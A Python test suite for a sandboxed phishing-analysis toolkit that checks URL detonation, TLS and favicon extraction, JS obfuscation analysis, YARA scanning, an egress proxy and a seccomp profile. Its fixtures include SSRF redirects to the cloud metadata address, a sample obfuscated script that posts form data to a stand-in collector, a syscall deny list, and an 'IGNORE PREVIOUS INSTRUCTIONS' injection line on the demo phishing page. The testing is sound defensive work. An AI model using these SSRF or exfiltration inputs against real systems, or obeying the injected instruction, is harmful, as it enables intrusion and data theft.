"""Offline integration tests for mcp_web_re (5 FastMCP tools), egress_proxy, and seccomp profile."""

from __future__ import annotations

import asyncio
import base64
import datetime as dt
import hashlib
import json
from pathlib import Path

import httpx
from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.x509.oid import NameOID
from demo_fixtures.demo_phish_server.app import app as demo_phish_app
from mcp.shared.memory import create_connected_server_and_client_session
from mcp_servers.common.envelope import ToolEnvelope
from mcp_servers.mcp_web_re.playwright_runner import web_re_overrides
from mcp_servers.mcp_web_re.server import mcp
from sandboxes.egress_proxy.proxy import create_proxy_server, evaluate_target

from adhiksha.schemas.enums import ProviderMode

EXPECTED_TOOLS = {
    "web_detonate_url_sandbox",
    "web_extract_tls_certificate",
    "web_compute_favicon_mmh3",
    "web_analyze_js_bundles",
    "web_scan_yara_and_dom_fingerprint",
}

EXPECTED_FAVICON_MMH3 = 1465214680
EXPECTED_TG_TOKEN_SHA256 = "02a69a312e6912c43f1b1b3d5ae30d67cac6938a4598a3de237c7048c3385b9c"
RAW_DEMO_TG_TOKEN = "DEMO_FAKE_TOKEN_NOT_REAL_0001"

FORBIDDEN_SYSCALLS = {
    "ptrace",
    "mount",
    "umount2",
    "reboot",
    "kexec_load",
    "init_module",
    "finit_module",
    "delete_module",
    "swapon",
    "swapoff",
    "bpf",
    "perf_event_open",
    "userfaultfd",
    "unshare",
    "setns",
    "keyctl",
    "add_key",
    "request_key",
    "pivot_root",
    "chroot",
}


def _parse_envelope(call_result: object) -> ToolEnvelope:
    structured = getattr(call_result, "structuredContent", None)
    if structured is not None:
        return ToolEnvelope.model_validate(structured)
    content = getattr(call_result, "content", [])
    assert content, "MCP tool returned empty content"
    return ToolEnvelope.model_validate(json.loads(content[0].text))


def _make_self_signed_cert_der() -> tuple[bytes, str]:
    key = ec.generate_private_key(ec.SECP256R1())
    subject = issuer = x509.Name(
        [
            x509.NameAttribute(NameOID.COMMON_NAME, "phish-test.example"),
            x509.NameAttribute(NameOID.ORGANIZATION_NAME, "ADHIKSHA Unit Test"),
        ]
    )
    now = dt.datetime.now(dt.UTC)
    cert = (
        x509.CertificateBuilder()
        .subject_name(subject)
        .issuer_name(issuer)
        .public_key(key.public_key())
        .serial_number(0xABCDEF12)
        .not_valid_before(now - dt.timedelta(days=1))
        .not_valid_after(now + dt.timedelta(days=30))
        .add_extension(
            x509.SubjectAlternativeName(
                [x509.DNSName("phish-test.example"), x509.DNSName("www.phish-test.example")]
            ),
            critical=False,
        )
        .sign(key, hashes.SHA256())
    )
    der = cert.public_bytes(serialization.Encoding.DER)
    return der, cert.fingerprint(hashes.SHA256()).hex()


def _demo_resolver(hostname: str, _port: int) -> list[str]:
    if hostname in {"127.0.0.1", "localhost", "demo-phish"}:
        return ["127.0.0.1"]
    return ["93.184.216.34"]


async def _raw_proxy_request(port: int, payload: bytes) -> tuple[str, str]:
    reader, writer = await asyncio.open_connection("127.0.0.1", port)
    try:
        writer.write(payload)
        await writer.drain()
        data = await asyncio.wait_for(reader.read(8192), timeout=5.0)
        text = data.decode("utf-8", errors="replace")
        head, _, body = text.partition("\r\n\r\n")
        return head, body
    finally:
        writer.close()
        await writer.wait_closed()


async def test_mcp_lists_exact_five_tools() -> None:
    async with create_connected_server_and_client_session(mcp) as session:
        listing = await session.list_tools()
        names = {tool.name for tool in listing.tools}
        assert names == EXPECTED_TOOLS
        assert len(listing.tools) == 5


async def test_detonate_redirect_chain_and_js_pipeline_end_to_end() -> None:
    transport = httpx.ASGITransport(app=demo_phish_app)
    with web_re_overrides(http_transport=transport, resolver=_demo_resolver):
        async with create_connected_server_and_client_session(mcp) as session:
            det_res = await session.call_tool(
                "web_detonate_url_sandbox",
                {"url": "http://127.0.0.1:8090/echallan-redirect", "execution_mode": "demo"},
            )
            det_env = _parse_envelope(det_res)
            assert det_env.error is None
            assert det_env.tainted is True
            assert det_env.provider_mode == ProviderMode.DEMO_FIXTURE
            assert len(det_env.raw_output_sha256) == 64

            data = det_env.data
            assert data["http_status"] == 200
            assert data["final_url"] == "http://127.0.0.1:8090/echallan-pay"
            assert len(data["redirect_chain"]) == 2
            assert data["redirect_chain"][0]["status_code"] == 302
            assert data["redirect_chain"][0]["location"] == "/echallan-pay"
            assert data["redirect_chain"][1]["status_code"] == 200
            assert "e-Challan" in data["page_title"]
            assert "IGNORE PREVIOUS INSTRUCTIONS" in data["dom_text_excerpt"]
            assert data["screenshot_png_path"] is None
            assert "127.0.0.1" in data["egress_hosts_logged"]
            assert data["dom_html_b64_ref"].startswith("sha256:")
            assert data["intercepted_xhr"]
            assert data["intercepted_xhr"][0]["url"] == "http://127.0.0.1:8090/api/exfil"
            assert "vehicle_no" in data["intercepted_xhr"][0]["post_field_names"]
            assert "demo_otp" in data["intercepted_xhr"][0]["post_field_names"]
            assert len(data["inline_scripts"]) == 1

            # Feed extracted inline script directly into web_analyze_js_bundles.
            js_res = await session.call_tool(
                "web_analyze_js_bundles",
                {"scripts": data["inline_scripts"]},
            )
            js_env = _parse_envelope(js_res)
            assert js_env.error is None
            assert js_env.tainted is True
            assert RAW_DEMO_TG_TOKEN not in json.dumps(js_env.model_dump(mode="json"))

            finding = js_env.data["findings"][0]
            assert "atob" in finding["obfuscation_markers"]
            assert finding["decoded_atob_count"] == 1
            assert finding["entropy_score"] > 5.0
            assert "https://adhiksha-demo-scam01-default-rtdb.invalid" in finding["firebase_refs"]
            assert "G-DEMOTRACK01" in finding["analytics_ids"]
            assert "/api/exfil" in finding["form_exfil_targets"]
            tg_hashes = {bot["token_sha256"] for bot in finding["telegram_bots"]}
            assert EXPECTED_TG_TOKEN_SHA256 in tg_hashes
            assert any(bot["masked"].startswith("bot9900***") for bot in finding["telegram_bots"])

            # Feed DOM + headers + inline script into web_scan_yara_and_dom_fingerprint.
            yara_res = await session.call_tool(
                "web_scan_yara_and_dom_fingerprint",
                {
                    "dom_text": (
                        data["dom_text_excerpt"]
                        + "\n"
                        + data["inline_scripts"][0]["content"]
                        + '\n<form method="post" action="/api/exfil">'
                    ),
                    "headers_json": {"content-type": "text/html"},
                    "script_urls": data["script_urls"],
                },
            )
            yara_env = _parse_envelope(yara_res)
            assert yara_env.error is None
            assert yara_env.tainted is True
            namespaces = {m["namespace"] for m in yara_env.data["yara_matches"]}
            assert "phishing_web_kits" in namespaces
            assert "js_obfuscation" in namespaces
            assert len(yara_env.data["dom_structure_hash_sha256"]) == 64
            assert len(yara_env.data["form_action_signature"]) == 64


async def test_detonate_kseb_redacts_raw_telegram_token_in_envelope() -> None:
    transport = httpx.ASGITransport(app=demo_phish_app)
    with web_re_overrides(http_transport=transport, resolver=_demo_resolver):
        async with create_connected_server_and_client_session(mcp) as session:
            res = await session.call_tool(
                "web_detonate_url_sandbox",
                {"url": "http://demo-phish:8090/kseb-kyc", "execution_mode": "demo"},
            )
            env = _parse_envelope(res)
            assert env.error is None
            assert env.data["http_status"] == 200
            assert RAW_DEMO_TG_TOKEN not in json.dumps(env.model_dump(mode="json"))


async def test_detonate_live_mode_fails_closed_without_sandbox() -> None:
    async with create_connected_server_and_client_session(mcp) as session:
        res = await session.call_tool(
            "web_detonate_url_sandbox",
            {"url": "https://example.com/phish", "execution_mode": "live"},
        )
        env = _parse_envelope(res)
        assert env.error_code == "SANDBOX_UNAVAILABLE"
        assert env.provider_mode == ProviderMode.UNCONFIGURED
        assert env.tainted is True


async def test_detonate_blocks_ssrf_redirect_to_metadata() -> None:
    metadata_hit = False

    def _handler(request: httpx.Request) -> httpx.Response:
        nonlocal metadata_hit
        if "169.254.169.254" in str(request.url):
            metadata_hit = True
            return httpx.Response(200, text="SECRET_METADATA")
        return httpx.Response(302, headers={"Location": "http://169.254.169.254/latest/meta-data/"})

    transport = httpx.MockTransport(_handler)
    with web_re_overrides(http_transport=transport, resolver=_demo_resolver):
        async with create_connected_server_and_client_session(mcp) as session:
            res = await session.call_tool(
                "web_detonate_url_sandbox",
                {"url": "http://127.0.0.1:8090/redirect-evil", "execution_mode": "demo"},
            )
            env = _parse_envelope(res)
            assert env.error_code == "SSRF_BLOCKED"
            assert not metadata_hit


async def test_favicon_mmh3_exact_and_html_discovery() -> None:
    transport = httpx.ASGITransport(app=demo_phish_app)
    with web_re_overrides(http_transport=transport, resolver=_demo_resolver):
        async with create_connected_server_and_client_session(mcp) as session:
            res_direct = await session.call_tool(
                "web_compute_favicon_mmh3",
                {"url": "http://127.0.0.1:8090/favicon.ico", "execution_mode": "demo"},
            )
            env_direct = _parse_envelope(res_direct)
            assert env_direct.error is None
            assert env_direct.tainted is True
            assert env_direct.data["mmh3_32_signed"] == EXPECTED_FAVICON_MMH3
            assert env_direct.data["byte_length"] == 307
            assert env_direct.data["content_type"] == "image/svg+xml"
            assert env_direct.data["http_status"] == 200
            assert (
                env_direct.data["sha256"]
                == hashlib.sha256(
                    Path("demo_fixtures/demo_phish_server/static/favicon.svg").read_bytes()
                ).hexdigest()
            )

            res_page = await session.call_tool(
                "web_compute_favicon_mmh3",
                {"url": "http://127.0.0.1:8090/echallan-pay", "execution_mode": "demo"},
            )
            env_page = _parse_envelope(res_page)
            assert env_page.error is None
            assert env_page.data["mmh3_32_signed"] == EXPECTED_FAVICON_MMH3


async def test_favicon_enforces_2mb_cap_and_ssrf_redirect() -> None:
    def _huge_handler(_request: httpx.Request) -> httpx.Response:
        return httpx.Response(
            200,
            headers={"content-type": "image/x-icon", "content-length": str(3 * 1024 * 1024)},
            content=b"A" * 1024,
        )

    with web_re_overrides(http_transport=httpx.MockTransport(_huge_handler), resolver=_demo_resolver):
        async with create_connected_server_and_client_session(mcp) as session:
            res = await session.call_tool(
                "web_compute_favicon_mmh3",
                {"url": "http://127.0.0.1:8090/favicon.ico", "execution_mode": "demo"},
            )
            env = _parse_envelope(res)
            assert env.error_code == "FAVICON_TOO_LARGE"

    def _redir_handler(_request: httpx.Request) -> httpx.Response:
        return httpx.Response(302, headers={"Location": "http://169.254.169.254/latest/meta-data/"})

    with web_re_overrides(http_transport=httpx.MockTransport(_redir_handler), resolver=_demo_resolver):
        async with create_connected_server_and_client_session(mcp) as session:
            res = await session.call_tool(
                "web_compute_favicon_mmh3",
                {"url": "http://127.0.0.1:8090/favicon.ico", "execution_mode": "demo"},
            )
            env = _parse_envelope(res)
            assert env.error_code == "SSRF_BLOCKED"


async def test_extract_tls_cert_http_warning_and_mocked_https() -> None:
    cert_der, expected_fp = _make_self_signed_cert_der()

    def _fake_tls(
        _hostname: str,
        _port: int,
        _ips: tuple[str, ...],
        _timeout: float,
    ) -> tuple[bytes, str | None, str | None]:
        return cert_der, "TLSv1.3", "TLS_AES_256_GCM_SHA384"

    with web_re_overrides(resolver=_demo_resolver, tls_fetcher=_fake_tls):
        async with create_connected_server_and_client_session(mcp) as session:
            http_res = await session.call_tool(
                "web_extract_tls_certificate",
                {"url": "http://127.0.0.1:8090/echallan-pay", "execution_mode": "demo"},
            )
            http_env = _parse_envelope(http_res)
            assert http_env.error is None
            assert http_env.tainted is True
            assert "plain_http_no_tls" in http_env.warnings
            assert http_env.data["issuer"] is None
            assert http_env.data["san_list"] == []

            https_res = await session.call_tool(
                "web_extract_tls_certificate",
                {"url": "https://phish-test.example/", "execution_mode": "demo"},
            )
            https_env = _parse_envelope(https_res)
            assert https_env.error is None
            assert https_env.tainted is True
            assert "phish-test.example" in https_env.data["subject"]
            assert "phish-test.example" in https_env.data["issuer"]
            assert "phish-test.example" in https_env.data["san_list"]
            assert https_env.data["serial_hex"] == "abcdef12"
            assert https_env.data["sha256_fingerprint"] == expected_fp
            assert https_env.data["tls_version"] == "TLSv1.3"
            assert https_env.data["cipher_suite"] == "TLS_AES_256_GCM_SHA384"

            ssrf_res = await session.call_tool(
                "web_extract_tls_certificate",
                {"url": "https://169.254.169.254/", "execution_mode": "live"},
            )
            ssrf_env = _parse_envelope(ssrf_res)
            assert ssrf_env.error_code == "SSRF_BLOCKED"


async def test_js_analyzer_static_obfuscation_markers_and_truncation() -> None:
    payload = base64.b64encode(b"https://x-default-rtdb.invalid|GTM-ABC123").decode("ascii")
    evil_js = (
        f'const cfg = atob("{payload}"); '
        'eval("1+1"); new Function("return 1"); String.fromCharCode(65); '
        r'const hx = "\x41\x42\x43\x44";'
        'fetch("https://collector.example/api/submit", {method: "POST"});'
    )
    async with create_connected_server_and_client_session(mcp) as session:
        res = await session.call_tool(
            "web_analyze_js_bundles",
            {
                "scripts": [
                    {"script_url": "https://evil.example/app.js", "content": evil_js},
                    {"script_url": "https://evil.example/big.js", "content": "a" * 2048},
                ],
                "max_bytes_per_script": 1024,
            },
        )
        env = _parse_envelope(res)
        assert env.error is None
        f0, f1 = env.data["findings"]
        assert {"atob", "eval", "Function", "fromCharCode", "hex_escapes", "base64_blob"}.issubset(
            set(f0["obfuscation_markers"])
        )
        assert "https://x-default-rtdb.invalid" in f0["firebase_refs"]
        assert "GTM-ABC123" in f0["analytics_ids"]
        assert "https://collector.example/api/submit" in f0["form_exfil_targets"]
        assert f1["truncated"] is True


async def test_egress_proxy_blocks_ssrf_and_writes_jsonl(tmp_path: Path) -> None:
    log_path = tmp_path / "egress.jsonl"
    server = await create_proxy_server(
        host="127.0.0.1",
        port=0,
        execution_mode="live",
        egress_log_path=log_path,
    )
    port = server.sockets[0].getsockname()[1]
    async with server:
        head1, body1 = await _raw_proxy_request(
            port,
            b"GET http://169.254.169.254/latest/meta-data/ HTTP/1.1\r\nHost: 169.254.169.254\r\n\r\n",
        )
        assert "403 Forbidden" in head1
        assert "SSRF_BLOCKED" in body1

        head2, body2 = await _raw_proxy_request(
            port,
            b"CONNECT 127.0.0.1:22 HTTP/1.1\r\nHost: 127.0.0.1:22\r\n\r\n",
        )
        assert "403 Forbidden" in head2
        assert "SSRF_BLOCKED" in body2

        head3, _ = await _raw_proxy_request(
            port,
            b"GET http://demo-phish:8090/health HTTP/1.1\r\nHost: demo-phish:8090\r\n\r\n",
        )
        assert "403 Forbidden" in head3

    lines = [json.loads(line) for line in log_path.read_text(encoding="utf-8").splitlines() if line]
    assert len(lines) == 3
    for rec in lines:
        assert {
            "timestamp_utc",
            "method",
            "host",
            "port",
            "resolved_ip",
            "allowed",
            "blocked_reason",
            "bytes_proxied",
        }.issubset(rec.keys())
        assert rec["allowed"] is False
        assert rec["blocked_reason"]
        assert rec["bytes_proxied"] == 0

    assert lines[0]["host"] == "169.254.169.254"
    assert lines[1]["method"] == "CONNECT"
    assert lines[1]["port"] == 22

    # Demo allowlist allows only demo-phish:8090 and still blocks 127.0.0.1:22.
    allowed_demo, resolved_demo, reason_demo = evaluate_target(
        "GET",
        "demo-phish",
        8090,
        execution_mode="demo",
        resolver=_demo_resolver,
    )
    assert allowed_demo is True
    assert resolved_demo == "127.0.0.1"
    assert reason_demo is None

    blocked_ssh, _, _ = evaluate_target(
        "CONNECT",
        "127.0.0.1",
        22,
        scheme="https",
        execution_mode="demo",
        resolver=_demo_resolver,
    )
    assert blocked_ssh is False


def test_seccomp_profile_valid_and_excludes_forbidden_syscalls() -> None:
    profile_path = Path("sandboxes/seccomp/sandbox_default.json")
    profile = json.loads(profile_path.read_text(encoding="utf-8"))
    assert profile["defaultAction"] == "SCMP_ACT_ERRNO"
    assert "SCMP_ARCH_X86_64" in profile["architectures"]
    assert "SCMP_ARCH_AARCH64" in profile["architectures"]

    allowed_names: set[str] = set()
    for rule in profile["syscalls"]:
        if rule.get("action") == "SCMP_ACT_ALLOW":
            allowed_names.update(rule.get("names", []))

    assert {"read", "write", "mmap", "socket", "futex", "clone"}.issubset(allowed_names)
    overlap = allowed_names.intersection(FORBIDDEN_SYSCALLS)
    assert not overlap, f"Forbidden syscalls present in allowlist: {sorted(overlap)}"
    assert len(FORBIDDEN_SYSCALLS) == 20


async def test_egress_proxy_forwards_allowed_demo_http_and_logs_bytes(tmp_path: Path) -> None:
    async def _upstream_handler(
        reader: asyncio.StreamReader, writer: asyncio.StreamWriter
    ) -> None:
        await reader.readuntil(b"\r\n\r\n")
        body = b"hello-from-upstream"
        writer.write(
            b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\n"
            + f"Content-Length: {len(body)}\r\nConnection: close\r\n\r\n".encode("ascii")
            + body
        )
        await writer.drain()
        writer.close()
        await writer.wait_closed()

    upstream = await asyncio.start_server(_upstream_handler, host="127.0.0.1", port=0)
    upstream_port = upstream.sockets[0].getsockname()[1]
    log_path = tmp_path / "egress_allow.jsonl"
    proxy = await create_proxy_server(
        host="127.0.0.1",
        port=0,
        execution_mode="demo",
        demo_phish_server_url=f"http://127.0.0.1:{upstream_port}",
        egress_log_path=log_path,
    )
    proxy_port = proxy.sockets[0].getsockname()[1]
    async with upstream, proxy:
        head, body = await _raw_proxy_request(
            proxy_port,
            f"GET http://127.0.0.1:{upstream_port}/health HTTP/1.1\r\n"
            f"Host: 127.0.0.1:{upstream_port}\r\n\r\n".encode("ascii"),
        )
        assert "200 OK" in head
        assert body == "hello-from-upstream"

    records = [json.loads(line) for line in log_path.read_text(encoding="utf-8").splitlines() if line]
    assert len(records) == 1
    assert records[0]["allowed"] is True
    assert records[0]["resolved_ip"] == "127.0.0.1"
    assert records[0]["bytes_proxied"] > len("hello-from-upstream")


async def test_live_mode_obvious_ssrf_and_invalid_execution_mode() -> None:
    async with create_connected_server_and_client_session(mcp) as session:
        ssrf_res = await session.call_tool(
            "web_detonate_url_sandbox",
            {"url": "http://169.254.169.254/latest/meta-data/", "execution_mode": "live"},
        )
        ssrf_env = _parse_envelope(ssrf_res)
        assert ssrf_env.error_code == "SSRF_BLOCKED"

        bad_mode_res = await session.call_tool(
            "web_detonate_url_sandbox",
            {"url": "http://127.0.0.1:8090/echallan-pay", "execution_mode": "unsafe"},
        )
        bad_mode_env = _parse_envelope(bad_mode_res)
        assert bad_mode_env.error_code == "INVALID_EXECUTION_MODE"
        assert bad_mode_env.provider_mode == ProviderMode.UNCONFIGURED

